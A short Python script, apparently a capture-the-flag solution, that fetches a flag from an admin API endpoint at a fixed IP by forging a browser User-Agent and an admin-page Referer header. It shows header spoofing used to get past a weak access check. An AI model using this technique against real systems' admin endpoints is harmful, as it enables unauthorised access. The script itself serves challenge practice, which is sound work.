import requests
url = "http://147.93.72.212:3003/api/admin/flag"
header = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",  #'This flag can only be accessed from a real web browser.'
    "Accept": "application/json",
    "Referer": "http://147.93.72.212:8085/admin", # We say we are coming from the admin page
}

content = requests.get(url,headers=header)
print(content.json())